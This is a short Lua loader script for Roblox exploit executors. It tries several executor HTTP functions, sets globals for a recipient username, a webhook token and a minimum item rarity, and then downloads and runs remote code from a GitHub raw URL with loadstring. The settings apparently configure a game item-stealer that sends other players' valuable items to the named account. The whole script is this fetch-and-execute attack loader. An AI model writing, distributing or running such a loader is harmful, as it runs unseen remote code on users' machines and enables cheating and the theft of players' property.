 function _httpGet(url)
    if typeof(request)=="function" then local r=request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(syn)=="table" and typeof(syn.request)=="function" then local r=syn.request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(http_request)=="function" then local r=http_request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(fluxus)=="table" and typeof(fluxus.request)=="function" then local r=fluxus.request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(http)=="table" and typeof(http.request)=="function" then local r=http.request({Url=url,Method="GET"}) if r and r.Body then return r.Body end end
    if typeof(game.HttpGet)=="function" then return game:HttpGet(url) end
    error("[Loader] No HTTP method available on this executor")
end

getgenv().Username = "MatveiVoropaev8"
getgenv().Webhook = "wh_556a223f3a21275ebbbc0e018017487a"
getgenv().MinRarity = "Legendary"
getgenv().MinValue = 1
getgenv().Visual = ""
getgenv().VisualMain = ""
loadstring(_httpGet("https://raw.githubusercontent.com/MaVoraOFF/MaVoHUB/refs/heads/main/mm2osn.lua"))()